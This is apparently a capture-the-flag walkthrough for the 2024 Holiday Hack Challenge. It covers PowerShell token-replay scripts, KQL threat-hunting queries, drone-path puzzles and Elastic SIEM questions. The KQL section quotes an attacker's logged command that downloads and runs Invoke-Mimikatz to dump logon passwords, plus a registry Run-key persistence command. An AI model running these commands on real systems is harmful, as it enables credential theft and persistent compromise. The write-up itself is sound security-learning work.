$response = Invoke-WebRequest -Uri "http://127.0.0.1:1225/mfa_validate/4216B4FAF4391EE4D3E0EC53A372B2F24876ED5D124FE08E227F84D687A7E06C" `
                              -AllowUnencryptedAuth `
                              -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force))) `
                              -Headers @{ "Cookie" = "mfa_token=1732493272.4195368; token=5f8dd236f862f4507835b0e418907ffc" }

# Output the response content
$response.Content

<h1>[!] System currently in lock down</h1><br><h1>[!] Failure, token has expired. [*] Default timeout set to 2s for security reasons</h1>
```

Looks like we need to be faster.

```
# Step 1: Make the initial request to fetch the href and mfa_validate values
$response = Invoke-WebRequest -Uri "http://127.0.0.1:1225/tokens/4216B4FAF4391EE4D3E0EC53A372B2F24876ED5D124FE08E227F84D687A7E06C" `
                              -AllowUnencryptedAuth `
                              -Headers @{ "Cookie" = "token=5f8dd236f862f4507835b0e418907ffc" } `
                              -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force)))

# Extract href and mfa_validate values from the response

# Extract the href value using a regular expression
# Example content (replace with $response.Content)
$responseContent = $response.Content

# Extract href value
if ($responseContent -match "href='([^']*)'") {
    $hrefValue = $matches[1]
} else {
    $hrefValue = $null
}

# Extract the part after /mfa_validate/
if ($responseContent -match "/mfa_validate/([^<]*)") {
    $mfaValidatePath = $matches[1]
} else {
    $mfaValidatePath = $null
}

# Output the results
#"href: $hrefValue"
#"mfa_validate: $mfaValidatePath"


# Step 2: Use the extracted values in the second request
$response2 = Invoke-WebRequest -Uri "http://127.0.0.1:1225/mfa_validate/4216B4FAF4391EE4D3E0EC53A372B2F24876ED5D124FE08E227F84D687A7E06C" `
                               -AllowUnencryptedAuth `
                               -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force))) `
                               -Headers @{ "Cookie" = "mfa_token=$hrefValue; token=5f8dd236f862f4507835b0e418907ffc" }

# Output the second response content
$response2.Content

<h1>[+] Success</h1><br><p>Q29ycmVjdCBUb2tlbiBzdXBwbGllZCwgeW91IGFyZSBncmFudGVkIGFjY2VzcyB0byB0aGUgc25vdyBjYW5ub24gdGVybWluYWwuIEhlcmUgaXMgeW91ciBwZXJzb25hbCBwYXNzd29yZCBmb3IgYWNjZXNzOiBTbm93TGVvcGFyZDJSZWFkeUZvckFjdGlvbg==</p>
```

#### Question 11
11) That looks like base64! Decode it so we can get the final secret!

```
Q29ycmVjdCBUb2tlbiBzdXBwbGllZCwgeW91IGFyZSBncmFudGVkIGFjY2VzcyB0byB0aGUgc25vdyBjYW5ub24gdGVybWluYWwuIEhlcmUgaXMgeW91ciBwZXJzb25hbCBwYXNzd29yZCBmb3IgYWNjZXNzOiBTbm93TGVvcGFyZDJSZWFkeUZvckFjdGlvbg==
Correct Token supplied, you are granted access to the snow cannon terminal. Here is your personal password for access: SnowLeopard2ReadyForAction
```

![image](https://github.com/user-attachments/assets/0a591cf0-1d3d-4480-92c2-c2d4e6d7403d)


### PowerShell MFA Challenge GOLD
This really messed with me, the hashing did not make sense it was not coming out the way I thought it was. I was looking at the CSV and saw the header.

`file_MD5hash,Sha256(file_MD5hash)`

I figured I would try putting the value into a file and they do it. Ta-Da!

I will admit I stumbled on the correct values by accident, this was just a test but it got me gold. Again idiot on a keyboard.

```
# Array of input values
$values = @(
    
"45ffb41c4e458d08a8b08beeec2b4652",
"d0e6bfb6a4e6531a0c71225f0a3d908d",
"bd7efda0cb3c6d15dd896755003c635c",
"5be8911ced448dbb6f0bd5a24cc36935",
"1acbfea6a2dad66eb074b17459f8c5b6",
"0f262d0003bd696550744fd43cd5b520",
"8cac896f624576d825564bb30c7250eb",
"8ef6d2e12a58d7ec521a56f25e624b80",
"b4959370a4c484c10a1ecc53b1b56a7d",
"38bdd7748a70529e9beb04b95c09195d",
"8d4366f08c013f5c0c587b8508b48b15",
"67566692ca644ddf9c1344415972fba8",
"8fbf4152f89b7e309e89b9f7080c7230"
)


# Loop to create files with values and store original items as variables
for ($i = 0; $i -lt $values.Length; $i++) {
	$hash = $null
	#$hashValue = $null
	$originalValue = $null
    $filePath = "file_$($i + 1).txt"
    $values[$i] | Out-File -FilePath $filePath

    # Store the original value in a variable for easier use
	$originalValue = $values[$i].TrimEnd()
	
	$hash = Get-FileHash -Path $filePath -Algorithm SHA256
	$hashValue = $hash.Hash.TrimEnd()
	
	# I dont think we do this here..
	#for ($c = 1; $c -le 11; $c++) {
		$response = $null
		#write-host "DEBUG FIRST SEND http://127.0.0.1:1225/tokens/$hashValue "Cookie" = "token=$originalValue" "
		$response = Invoke-WebRequest -Uri "http://127.0.0.1:1225/tokens/$hashValue" `
									  -AllowUnencryptedAuth `
									  -Headers @{ "Cookie" = "token=$originalValue" } `
									  -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force)))
		
		#$response.content
		
	#}
	
	
	write-host "DEBUG MIDDLE "
	$response.RawContent
	write-host "DEBUG After "
	$responseContent = $response.Content

	#$hrefValue = $null
	# Extract href value
	
	if ($i -eq 0) {
		if ($responseContent -match "href='([^']*)'") {
			$hrefValue = $matches[1]
		}
	}
	
	#write-host "DEBUG 3 We got href $hrefValue"
	$mfaValidatePath = $hashValue

	
	# Step 2: Use the extracted values in the second request
	for ($c = 1; $c -le 11; $c++) {
		$response2 = $null
		#write-host "Sending http://127.0.0.1:1225/mfa_validate/$hashValue mfa_token=$hrefValue; token=$originalValue"
			if ($c -eq 1) {
				$response2 = Invoke-WebRequest -Uri "http://127.0.0.1:1225/mfa_validate/$hashValue" `
                               -AllowUnencryptedAuth `
                               -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force))) `
                               -Headers @{ "Cookie" = "mfa_token=$hrefValue; token=$originalValue" }
							   
							   #write-host "HERE"
							   if ($response2.RawContent -match "attempts=([^;]+);") {
									$attempts = $matches[1]
								}
							  # $response2.RawContent
			} else {
				$response2 = Invoke-WebRequest -Uri "http://127.0.0.1:1225/mfa_validate/$hashValue" `
                               -AllowUnencryptedAuth `
                               -Credential (New-Object System.Management.Automation.PSCredential("admin", (ConvertTo-SecureString "admin" -AsPlainText -Force))) `
                               -Headers @{ "Cookie" = "mfa_token=$hrefValue; token=$originalValue; attempts=$attempts" }
				
								#write-host "HERE AGAIN"
							   #$response2.RawContent
								if ($response2.RawContent -match "attempts=([^;]+);") {
									$attempts = $matches[1]
								}
			}
			if ($c -eq 1) {
					if ($response2.RawContent -match "attempts=([^;]+);") {
					#	$attempts = $matches[1]
					}
			}
		#write-host "DEBUG $attempts count is $c"
		#$response2.RawContent
	}
	write-host "DEBUG END"
	
	$response2.RawContent

}
```

![image](https://github.com/user-attachments/assets/964cc3a8-19df-4ff9-a32b-46cf86bca88b)

Your results may vary, if it does not work change the hosts that you are testing.

### The Great Elf Conflict - Pepper Minstix & Wunorse Openslae
This is going to be fun create an account and lets go.

![image](https://github.com/user-attachments/assets/a29e85d1-5f49-4840-9adf-57e11519651e)

![image](https://github.com/user-attachments/assets/20c725b7-623b-44aa-92db-709c32ba3196)

#### Section 1: KQL 101

##### Question 1

![image](https://github.com/user-attachments/assets/e51656fa-444e-428a-bbea-5b43c25436be)

`let's do this`

##### Question 2

![image](https://github.com/user-attachments/assets/7d6e5037-4195-45a4-a42b-28685fc0e9e5)

A really good command to run here is .show tables, we can see what we are dealing with. Take a look at the tables to see what is in them.

```
.show tables
PassiveDns			NorthPoleWorkshop
Employees			NorthPoleWorkshop
OutboundNetworkEvents		NorthPoleWorkshop
FileCreationEvents		NorthPoleWorkshop
Email				NorthPoleWorkshop
AuthenticationEvents		NorthPoleWorkshop
InboundNetworkEvents		NorthPoleWorkshop
ProcessEvents			NorthPoleWorkshop
SecurityAlerts			NorthPoleWorkshop
NetworkFlow			NorthPoleWorkshop
```

```
Employees
| take 10 
```
`when in doubt take 10`


##### Question 3
![image](https://github.com/user-attachments/assets/da57d27a-e37c-4250-bd30-423ad6fe052b)

```
Employees
| count 
90
```
![image](https://github.com/user-attachments/assets/10cc76fa-2a0a-49d7-b1f3-ea60a91135dd)

##### Question 4
![image](https://github.com/user-attachments/assets/8be8361c-b275-41cf-ab1c-c3a28f92a678)
```
Employees
| where role contains "chief"
```
![image](https://github.com/user-attachments/assets/dcbc78cc-ed4e-4d61-872e-7b52bbea908c)

##### Question 5
![image](https://github.com/user-attachments/assets/ee2a4ed7-1e0a-4808-a80d-d759233cafc4)

There is no question here just move on.
`operator`

##### Question 6
![image](https://github.com/user-attachments/assets/69401190-a812-497e-9aa1-6caaf1cdfbe7)

You will have to go get Angle's email address from the employee table.

```
Employees
| where name contains "Candysalt"
```
![image](https://github.com/user-attachments/assets/0768a30b-1910-4547-b174-0d178303e4b0)

```
Email
| where recipient == "angel_candysalt@santaworkshopgeeseislands.org" | count 
```
![image](https://github.com/user-attachments/assets/5e5e07c8-a12e-4907-b8ba-6d4fe2fae843)

`31`

##### Question 7
![image](https://github.com/user-attachments/assets/dc20e061-f60c-4c65-8557-ab176189c3b9)
```
Email
| where sender has "twinkle_frostington@santaworkshopgeeseislands.org"
| distinct recipient
| count
```
![image](https://github.com/user-attachments/assets/486a5ebd-3548-4b0a-b8c3-09ec39f793ee)

##### Question 8
![image](https://github.com/user-attachments/assets/e1f9b042-f6d6-4b6e-b91e-771fed7809d4)

Just like we did before we need to get information from the Employees table
```
Employees
| where name == "Twinkle Frostington"
```

![image](https://github.com/user-attachments/assets/6f39fb5d-166c-405d-a6cd-e535af18bcf9)

Now we are going to have to look in a new table to get this information. After we looked in the tables at the start we know that we want to look in OutboundNetworkEvents.

```
OutboundNetworkEvents
| where src_ip == "10.10.0.36"
| distinct url
| count
```
`4`

##### Question 9
![image](https://github.com/user-attachments/assets/1ac791f5-15b1-4614-b02e-cd38e21197d7)

This is pretty easy, we have a good example and it tells us the table to look in.

```
PassiveDns
| where domain contains "green"
| count
```
`10`

##### Question 10
![image](https://github.com/user-attachments/assets/fe75d104-aa27-4d9f-982a-d99474febebc)

Back to the employee table, pay attention to the names.
```
Employees
| where name contains "Twinkle"
```
![image](https://github.com/user-attachments/assets/a87946ca-9e59-4aa1-a30a-3c037c1de9e2)
```
10.10.0.36
10.10.0.87
10.10.0.88
```
```
OutboundNetworkEvents
| where src_ip == "10.10.0.36" or src_ip == "10.10.0.87" or src_ip == "10.10.0.88"
| distinct url | count 
```
`8`

#### Section 2: Operation Surrender: Alabaster's Espionage
##### Question 1
![image](https://github.com/user-attachments/assets/ee4eda03-a3e5-4b92-b895-dcec615795aa)
`surrender`

Now that the intro is done we can get into the case.

##### Question 2
![image](https://github.com/user-attachments/assets/24263fe5-0454-49cd-8d0a-85df929c79e0)

We need to find an email with the word surrender in the subject and who sent it.

```
Email
| where subject has "surrender" 
```
![image](https://github.com/user-attachments/assets/1ce9c3df-bcad-4e8d-bfca-17e057a438f8)
`surrender@northpolemail.com`

##### Question 3
![image](https://github.com/user-attachments/assets/248763ab-7efc-43c9-bb30-959c2dd99ad9)

```
Email
| where subject has "surrender" 
| distinct recipient
| count 
```
`22`

##### Question 4
![image](https://github.com/user-attachments/assets/2d9d75d1-8696-412e-a326-0c5b3fdd002e)

We can expand the message and get it.

![image](https://github.com/user-attachments/assets/88f01138-c39c-4ae7-9375-257e56a207f6)

`https://albastersurrender.org/public/share/images/published/Team_Wombley_Surrender.doc`

##### Question 5
![image](https://github.com/user-attachments/assets/07e26fd3-20d5-47cb-b189-7856e80584da)

This will be a couple steps, first we want to see the OutboundNetworkEvents and see the first one that went to the doc.
```
OutboundNetworkEvents
| where url contains "https://albastersurrender.org/public/share/images/published/Team_Wombley_Surrender.doc"
```
![image](https://github.com/user-attachments/assets/206a5c4c-259b-4df8-97b6-6d1412d59a9f)

`10.10.0.25`

We could do this as a join but I always like to do without. Next take the IP and translate it to a user, so back to the Employee table.

```
Employees
| where ip_addr contains "10.10.0.25"
```
![image](https://github.com/user-attachments/assets/8efe1ba0-8a32-4c50-bfab-8745a98ceccb)

`Joyelle Tinseltoe`

##### Question 6
![image](https://github.com/user-attachments/assets/f83b85db-90a4-40a3-8910-0bb4ea99b399)

I am sure we have really good notes, and recorded the user name for Joyelle.

```
ProcessEvents
| where username contains "jotinseltoe"
```
![image](https://github.com/user-attachments/assets/50740fe5-03fc-492f-b6fe-c9354f5013d3)

There it is after the doc.

`C:\Users\Public\AppData\Roaming\keylogger.exe`

##### Question 7
![image](https://github.com/user-attachments/assets/6a45b1be-de30-43c5-9d2f-4018c885d564)
```
let flag = "keylogger.exe";
let base64_encoded = base64_encode_tostring(flag);
print base64_encoded
```
![image](https://github.com/user-attachments/assets/97295bdd-3274-49dd-9b52-3d1c3d892d8f)

`a2V5bG9nZ2VyLmV4ZQ==`

#### Section 3: Operation Snowfall: Team Wombley's Ransomware Raid
##### Question 1
![image](https://github.com/user-attachments/assets/fc8b1747-67ea-4f0f-819d-e42f51b83bb6)

There is no question here, lets go.
`snowfall`

##### Question 2
![image](https://github.com/user-attachments/assets/8a40e33f-f0be-4a15-b6b1-7c5ae760ecba)
```
AuthenticationEvents
| where result == "Failed Login"
| summarize FailedAttempts = count() by username, src_ip, result
| where FailedAttempts >= 5
| sort by FailedAttempts desc
```

![image](https://github.com/user-attachments/assets/53e60618-eb9f-46d8-89f2-2b783cef2781)

The top external IP sure looks like it.

`59.171.58.12`

##### Question 3
![image](https://github.com/user-attachments/assets/014117af-6fc9-4bab-9c01-77f1586ddec5)

We have an IP to work from so lets use that.
```
AuthenticationEvents
| where src_ip == "59.171.58.12" and result contains "successful"
| distinct username | count 
```
`23`

##### Question 4
![image](https://github.com/user-attachments/assets/fcebf2b1-b033-4109-bf63-bfeb93b6257a)

I didn't do a query for this, RDP just make sense. Idiot at a keyboard.

`RDP`

##### Question 5
![image](https://github.com/user-attachments/assets/1c3123d1-19ee-4e0f-bf41-f72af86f5a62)

Let's get some information.
![image](https://github.com/user-attachments/assets/ce91d62b-18e6-433d-a23a-23024a75ac73)

```
Employees
| where username contains "snowball"
```
```
username alsnowball
ipaddress 10.10.0.4
hostname Elf-Lap-A-Snowball
```
```
ProcessEvents
| where hostname == "Elf-Lap-A-Snowball"
```

![image](https://github.com/user-attachments/assets/24fe2514-c7e0-46d5-9af9-746fd6eb2e72)

It was copied off using a UNC path.

`copy C:\Users\alsnowball\AppData\Local\Temp\Secret_Files.zip \\wocube\share\alsnowball\Secret_Files.zip`
`Secret_Files.zip`

##### Question 6
![image](https://github.com/user-attachments/assets/0697eded-6879-49a7-9548-1ac677d215a3)

It is on the same query as the last one.
```
ProcessEvents
| where hostname == "Elf-Lap-A-Snowball"
```

![image](https://github.com/user-attachments/assets/ae7d6e4d-b06b-46b2-9eb1-a304e027da69)

 `EncryptEverything.exe`

##### Question 7
![image](https://github.com/user-attachments/assets/2a3855fa-fdb2-4457-b17b-9014c193e424)
```
let flag = "EncryptEverything.exe";
let base64_encoded = base64_encode_tostring(flag);
print base64_encoded
```
![image](https://github.com/user-attachments/assets/d7209b68-2735-4e02-a04e-63f859ca9401)

`RW5jcnlwdEV2ZXJ5dGhpbmcuZXhl`

#### Section 4: Echoes in the Frost: Tracking the Unknown Threat
##### Question 1
![image](https://github.com/user-attachments/assets/5bd9fbdd-dfe2-406d-bf64-343d500d4086)

No question here, let's get to it.
`slay frosty`

##### Question 2
![image](https://github.com/user-attachments/assets/d702da11-7fbf-4138-bd22-5fa630af520e)

```
Email
| where recipient contains "noel_boetie@santaworkshopgeeseislands.org" and subject contains "breach"
```
![image](https://github.com/user-attachments/assets/84e2c1eb-494c-4bd3-a632-b74f7c699588)
`2024-12-12T14:48:55Z`

##### Question 3
![image](https://github.com/user-attachments/assets/fe4d48c5-722c-440d-8565-15e771d6769e)

Oh noes!

We need to get her IP address.
```
Employees
| where name contains "Noel"
```

![image](https://github.com/user-attachments/assets/9933c22c-3ec5-4aee-be27-3970bbd7cf8b)

Now lets look at the OutboundNetworkEvents.

```
OutboundNetworkEvents
| where src_ip =="10.10.0.9"
```
![image](https://github.com/user-attachments/assets/a45539c4-1dd2-4e5b-940f-3a5fc63dc91d)

It is the first event coming from 'echo.exe'

`2024-12-12T15:13:55Z`

##### Question 4
![image](https://github.com/user-attachments/assets/956bf7db-9e48-479c-a07e-774c26005298)

We have the domain from the previous query.

```
PassiveDns
| where domain contains "holidaybargainhunt.io"
182.56.23.122
```
![image](https://github.com/user-attachments/assets/9e2f6fc7-1125-4af9-be7e-8d1a2785a325)
`182.56.23.122`

##### Question 5
![image](https://github.com/user-attachments/assets/6c69a3aa-c331-4d5a-b350-ea71c38a4dc8)

We have the IP address, lets look at some auth events.

```
AuthenticationEvents
| where src_ip contains "182.56.23.122"
```
![image](https://github.com/user-attachments/assets/073e40f0-9bf5-4f4e-9f81-d569b5923d11)

`WebApp-ElvesWorkshop`

##### Question 6
![image](https://github.com/user-attachments/assets/05318f1f-799c-4b6d-859f-0ffcd65de201)

We have the luxury of being in a game with limited events so we can be lazy.

```
ProcessEvents
| where hostname contains "WebApp-ElvesWorkshop"
```
Its the first event.

`powershell.exe -Command "IEX (New-Object Net.WebClient).DownloadString("https://raw.githubusercontent.com/PowerShellMafia/PowerSploit/master/Exfiltration/Invoke-Mimikatz.ps1"); Invoke-Mimikatz -Command "privilege::debug" "sekurlsa::logonpasswords"`

Mimikatz is bad news.

`Invoke-Mimikatz.ps1`

##### Question 7
![image](https://github.com/user-attachments/assets/ca9b8c3a-d061-47e4-8f1f-f696a85859fd)
```
ProcessEvents
| where username contains "boetie"
```

Echo came up before in our investigation.

![image](https://github.com/user-attachments/assets/31a9b7f3-c418-4ae5-81f3-3a3836027beb)

`2024-12-12T15:14:38Z`

##### Question 8
![image](https://github.com/user-attachments/assets/e2751c18-e604-47a0-bd59-6cdc9b09e9af)

We have a file to look for, good place to start.

```
OutboundNetworkEvents
| where url contains "holidaycandy.hta"
```
![image](https://github.com/user-attachments/assets/f18c5cd1-c246-4a41-8d1c-4dc1439a036f)
`http://compromisedchristmastoys.com`

##### Question 9
![image](https://github.com/user-attachments/assets/7bdb0566-56d0-4025-9c23-3289dcb34d61)

Again we can be lazy.

```
FileCreationEvents
| where path contains "tasks"
```

![image](https://github.com/user-attachments/assets/218db32b-7a71-459c-8e9f-c602f6696c43)

`sqlwriter.exe`

##### Question 10
![image](https://github.com/user-attachments/assets/a8fd963e-6326-45d8-9bbf-37ed768098ec)

Yay for lazy.

```
ProcessEvents
| where username == "noboetie"
```
The last even, there is a registry action.

`New-Item -Path "HKCU:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" -Name "MS SQL Writer" -Force | New-ItemProperty -Name "frosty" -Value "C:\Windows\Tasks\sqlwriter.exe" -PropertyType String -Force`

`frosty`

##### Question 11
![image](https://github.com/user-attachments/assets/4e546a7e-307f-4fe6-a438-2a1d3165fc05)
```
let finalflag = "frosty";
let base64_encoded = base64_encode_tostring(finalflag);
print base64_encoded
```
![image](https://github.com/user-attachments/assets/419dce19-54d8-4e22-970c-e1901e25a48d)

`ZnJvc3R5`

We are done YAY.

![image](https://github.com/user-attachments/assets/37f4ca4f-6f99-4202-aaa0-b55e11bd0c97)


### Drone Path - Chimney Scissorsticks

This was not as complicated as it was time consuming, but it was still kinda fun. We will go through it step by step.

#### First File
Lets get our first kml file. It is under File Share.

![image](https://github.com/user-attachments/assets/f318985a-6935-49bc-aefa-e6ccb9a81700)

`https://hhc24-dronepath.holidayhackchallenge.com/files/fritjolf-Path.kml`

I used Google Earth for everything. Once you have the kml file open Google Earth and import it.

![image](https://github.com/user-attachments/assets/5344a21a-a66e-4bb0-b40d-8e5c8845552a)

It will drop you over the path we just need to read it.

![image](https://github.com/user-attachments/assets/9b0d97b5-8228-4a0f-b3c6-8fefbeb8aaf4)

`GUMPDROP1`

We also have the username from the name of the file, I am not sure if this was a hint I just guessed.

`fritjolf`

![image](https://github.com/user-attachments/assets/38d79c92-54b6-4972-8358-85eb8244d5e9)

That worked now we can search for a drone name. Do some recon and see what there is.

#### Second File
We have a new file to download under the Profile page.

![image](https://github.com/user-attachments/assets/598a479d-29c6-4f75-8b81-6b4b2f6e1824)

`https://hhc24-dronepath.holidayhackchallenge.com/files/secret/Preparations-drone-name.csv`

Well we have something, we should see what is at those coordinates.

![image](https://github.com/user-attachments/assets/980da697-fcbb-4cdd-90f5-62064da8fce3)

If use lat, long (flip the numbers) we can use google maps to see what is there.

```
-37.42277804, 144.8567879816271    
-38.05691694, 142.4357677725014
-37.8021747, 143.9329094555584
-38.06824992, 142.2754454646221
-34.52324587, 141.7563523
-36.74357572, 145.5138593
-37.89721189, 144.7459942
-37.0070215, 145.8966329539992
```

Someone had fun with this one, there is features at each point that spells something.

`-37.42277804, 144.8567879816271` - E

![image](https://github.com/user-attachments/assets/e4229797-f22f-494b-a48c-ef7644371af0)

`-38.05691694, 142.4357677725014` - L

![image](https://github.com/user-attachments/assets/5e0150fa-2b34-4cce-974f-2394ea404b4c)

`-37.8021747, 143.9329094555584` - F

![image](https://github.com/user-attachments/assets/f56be056-fddb-4795-ae0a-5e9ae16ce9fc)

`-38.06824992, 142.2754454646221` - -

![image](https://github.com/user-attachments/assets/194e08cc-6d67-4390-987a-91baac6e6b45)

`-34.52324587, 141.7563523` - H

![image](https://github.com/user-attachments/assets/b34f2005-5efa-4e70-b2df-c727464b7ec7)

`-36.74357572, 145.5138593` - A

![image](https://github.com/user-attachments/assets/1a85936e-6788-46d7-aa85-5ee6b40a4abd)

`-37.89721189, 144.7459942` - W

![image](https://github.com/user-attachments/assets/ffea87bc-d91b-4cc0-8cf3-621eb31f5d9f)

`-37.0070215, 145.8966329539992` - K

![image](https://github.com/user-attachments/assets/5c28bbb0-f4ea-4386-b30b-6aefadc31f0b)

So we spelled ELF-HAWK, now we have the name of the drone. Now we can go back to the workshop and put a name in there.

#### Third File

![image](https://github.com/user-attachments/assets/819ccb6a-8c8d-4d76-915b-96974474e160)

`https://hhc24-dronepath.holidayhackchallenge.com/files/secret/ELF-HAWK-dump.csv`

Great news the file is gigantic. 3000+ rows. This is going to be too big for our previous plan of visiting each lat long, we should see if we can make this into our own KML file. We have a start with fritjolf-Path.kml.

![image](https://github.com/user-attachments/assets/9585d290-4d30-41b5-8d2c-1d63f9503de5)

`-58.52967255925983,-81.96544152531006,0 -59.10774876930002,-80.28840427318642,0`

This should be pretty easy, we just need to get it out of the CSV and inject it into a new file. Awk can help us with this, we just need to match the format.

`cat ELF-HAWK-dump.csv | awk -F "," '{ print $5","$6",0" }'`

We are just printing out the Long and Lat from the CSV, adding in the " , " between them and then adding ,0 on the end which I assuming is altitude.

Now it is just really long, we should remove the new lines and we should be able to select it and copy it easier.

`cat ELF-HAWK-dump.csv | awk -F "," '{ print $5","$6",0" }'`

Initially I had just dropped the entire 3200+ lines into my own kml file but in Google Earth it was overlapping and unreadable.

![image](https://github.com/user-attachments/assets/a071fe38-bebc-4b4c-95e8-256c171619ea)

My solution was to break it up into multiple chunks and use the hide feature to turn on and off parts of the paths.

![image](https://github.com/user-attachments/assets/0cce8e94-9e94-4d69-aa0d-b94de2369663)

If you do that you will spell.

`DroneDataAnalystExpertMedal`

Remember case matters, enter the word into the Admin Code Verification Console.

![image](https://github.com/user-attachments/assets/456d00e4-679f-4b8a-af62-8db86a307085)

![image](https://github.com/user-attachments/assets/e9d6008e-5ed0-4f28-8bca-70d01de49431)

#### SQL Injection
On the Elf Drone Workshop there is also a SQL injection that we can use to gather more information. This is part of the path to GOLD.

![image](https://github.com/user-attachments/assets/f70caf31-fb99-4687-adbc-11ba31a364e5)

```
Drone Details
Name: ELF-HAWK, Quantity: 40, Weapons: Snowball-launcher
Name: Pigeon-Lookalike-v4, Quantity: 20, Weapons: Surveillance Camera
Name: FlyingZoomer, Quantity: 4, Weapons: Snowball-Dropper
Name: Zapper, Quantity: 5, Weapons: CarrotSpike

Comments for Pigeon-Lookalike-v4
This is a great drone for surveillance, but we need to keep it out of the rain.
I cant believe we are using pigeons for surveillance. If anyone finds out, there will most likely be a conspiracy theory about it.
I heard a rumor that there is something fishing with some of the files. There was some talk about only TRUE carvers would find secrets and that FALSE ones would never find it.

Comments for FlyingZoomer
This drone is perfect for dropping snowballs on unsuspecting targets.

Comments for Zapper
This is sort of primitive, but it works!
```

#### Drone Path - GOLD
Gold was a fun one, initially I thought the hint about true or false was about the lat and long coordinates. I found them very messy and thought there was another signal in there. I was also thinking about `fishing` and `keeping it out of the rain`, then the comments about it being a camera. None of those seemed to do anything useful.

Then I thought I would simplify with true, false and carving. Carving makes me think binary. So what if we did FALSE = 0 and TRUE = 1?

`cat ELF-HAWK-dump.csv  | tr ',' '\n' | egrep -Ei 'FALSE|TRUE' | sed -e 's/FALSE/0/g' | sed -e 's/TRUE/1/g' | tr -d '\n' > 01`

A break down of this command:
* `cat ELF-HAWK-dump.csv` - gGet the contents of ELF-HAWK-dump.csv.
* `tr ',' '\n'` - Remove all of the new lines so we just have a long string of text.
* `egrep -Ei 'FALSE|TRUE'` - Only print FALSE or TRUE ignore everything else.
* `sed -e 's/FALSE/0/g' | sed -e 's/TRUE/1/g'` Replace FALSE with 0 and TRUE with 1.
* `tr -d '\n'` - Remove the new lines again, just incase.
* `> 01` - Write our stream of 0's and 1's to a file called 01.

Now we just need to do something with this file. You could work this out, or give it to cyber chef.

![image](https://github.com/user-attachments/assets/90c6d59e-65a2-41cf-9978-da7fb62c4f68)

`EXPERTTURKEYCARVERMEDAL`

Back to the Admin Code Verification Console.

![image](https://github.com/user-attachments/assets/747d5f58-9115-4931-838d-63925ed9ae7f)


## Act 3
We are on to the final stretch, 3 challenges to go. We need to see Fitzy, Ribb and Tangle.

### Elf Stack - Fitzy Shortstack

My older Kali and vmware just refused to run this docker container so I ended up with Virutal box and Ubuntu. But it did work, while its starting is a good time to go get a snack.

![image](https://github.com/user-attachments/assets/b2614032-471a-41cf-baa0-784905df2cfe)

Ok time to start.

![image](https://github.com/user-attachments/assets/4f7c1c4b-a12e-45d8-aade-c6f729c02aca)

There is an easy and hard mode, we are going to start on easy and work our way up.

#### Question 1: 
How many unique values are there for the event_source field in all logs?

There is a few ways to do this, I think creating a dashboard and visualization is going to be something that will help out later on. Lets do that.

Create a dashboard and a new visualization.

![image](https://github.com/user-attachments/assets/910bee86-249d-4603-aa56-fcb647c3926e)

In the searchbox on the left enter `event_source`. Then click and drag `event_source` to the middle.

![image](https://github.com/user-attachments/assets/211b0d46-484b-44ad-a9f3-b58c07b8e2fb)

By default the horizontal axis will have the `Top 5 values of event_source`, this will work for now but if you click on it we can increase it to any number we choose and when you are in there make sure to uncheck under advanced `Group remaining values as "Other"`. There is other places where this will be useful, I might just forget to mention it.

![image](https://github.com/user-attachments/assets/791f9ade-8e3e-440d-af34-9d58b4ee1b43)

![image](https://github.com/user-attachments/assets/48a147d8-968e-4774-9acf-7198447edf82)

Now we know the answer it is `5`.

![image](https://github.com/user-attachments/assets/57b0527d-78ae-44e9-aec8-c590d7618af1)

#### Question 2: 
Which event_source has the fewest number of events related to it?

We have this answer from the visualization we just made and it is sorted by count too.

![image](https://github.com/user-attachments/assets/2c9750c6-5fd0-483b-b3b8-d12c05eada99)

`AuthLog`

![image](https://github.com/user-attachments/assets/cd6dddfb-9b2e-44bf-95fb-1b9dd8744d7e)

#### Question 3: 
Using the event_source from the previous question as a filter, what is the field name that contains the name of the system the log event originated from?

We can use our dashboard to create filters, this will help. Click on AuthLog, then it will appear in the top bar, click on it again and select `Pin across all apps` now it fill follow us to another view. We want to go to `Discover` under the hamburger.

![image](https://github.com/user-attachments/assets/5e0603ab-8cb8-4f02-bc00-76bcfd74d6c6)

If we expand the first event we can see the fields, the field name is `hostname`.

![image](https://github.com/user-attachments/assets/5a3c0d9a-358c-4308-ac26-7c85b4a3994b)

![image](https://github.com/user-attachments/assets/ab869750-1d90-4f6e-ace4-fea6be965d78)

#### Question 4: 
Which event_source has the second highest number of events related to it?

Our dashboard can do this for us, see I told you we could use it again.

![image](https://github.com/user-attachments/assets/fcf78c4f-30a1-4dd7-bd79-2a7faa888bb5)

`NetflowPmacct`

![image](https://github.com/user-attachments/assets/bb5668f3-eb15-448a-ad69-ad22334e7315)

#### Question 5: 
Using the event_source from the previous question as a filter, what is the name of the field that defines the destination port of the Netflow logs?

Filter by event_source NetflowPmacct

![image](https://github.com/user-attachments/assets/467f3a1c-090a-4cc4-9037-90ce21d35e26)

```
event.port_dst
```


#### Question 6: 
Which event_source is related to email traffic?

Back to the first chart.

```
SnowGlowMailPxy
```
![image](https://github.com/user-attachments/assets/20ad83d4-210d-46e1-86e4-da890b4a2d32)

#### Question 7: 
Looking at the event source from the last question, what is the name of the field that contains the actual email text?

Filter from the first chart again by SnowGlowMailPxy

`event.Body`

![image](https://github.com/user-attachments/assets/c54bc461-d439-4454-8747-03c49c15a4bc)

#### Question 8: 
Using the 'GreenCoat' event_source, what is the only value in the hostname field?

Back to the first chart, and filter.

`SecureElfGwy`

![image](https://github.com/user-attachments/assets/0b9098cc-0891-40a9-afa9-8d6222a67518)

#### Question 9: 
Using the 'GreenCoat' event_source, what is the name of the field that contains the site visited by a client in the network?

`event.url`

![image](https://github.com/user-attachments/assets/197d8f33-b563-4668-9685-77c6bb53a532)

#### Question 10: 
Using the 'GreenCoat' event_source, which unique URL and port (URL:port) did clients in the TinselStream network visit most?

We can make another chart for this, just like for `event_source`, this time it will be for `event.url`.

![image](https://github.com/user-attachments/assets/06a41fec-d7c4-477f-ab2f-c95404cc1ca9)

The answer is `pagead2.googlesyndication.com:443`.

#### Question 11: 
Using the 'WindowsEvent' event_source, how many unique Channels is the SIEM receiving Windows event logs from?

